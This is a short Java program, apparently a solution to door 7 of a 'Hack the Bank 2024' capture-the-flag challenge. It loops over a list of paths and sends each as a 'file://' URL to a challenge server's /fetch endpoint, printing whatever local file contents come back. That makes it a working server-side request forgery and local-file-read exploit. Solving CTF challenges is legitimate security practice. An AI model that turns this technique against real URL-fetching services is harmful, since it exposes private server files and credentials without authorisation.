package org.konstantinafonin.hackthebank.year2024.door7;

import common.Resources;
import org.konstantinafonin.hackthebank.year2024.common.HttpCalls;

import java.util.Map;

public class FilesFetcher {
    public static void main(String[] args) throws Exception {

        String[] lines = Resources.readLines("hackthebank/year2024/door7/files_to_fetch.txt");

        for (String directory : lines) {
            String response = HttpCalls.callEndpoint(
                    "http://rudolphnav.norwayeast.azurecontainer.io:3006/fetch",
                    "POST",
                    Map.of("url", "file://" + directory));

            if (!response.startsWith("Failed to fetch data.")) {
                System.out.printf("response for %s: \n%s\n\n", directory, response);
            }


        }

    }

}
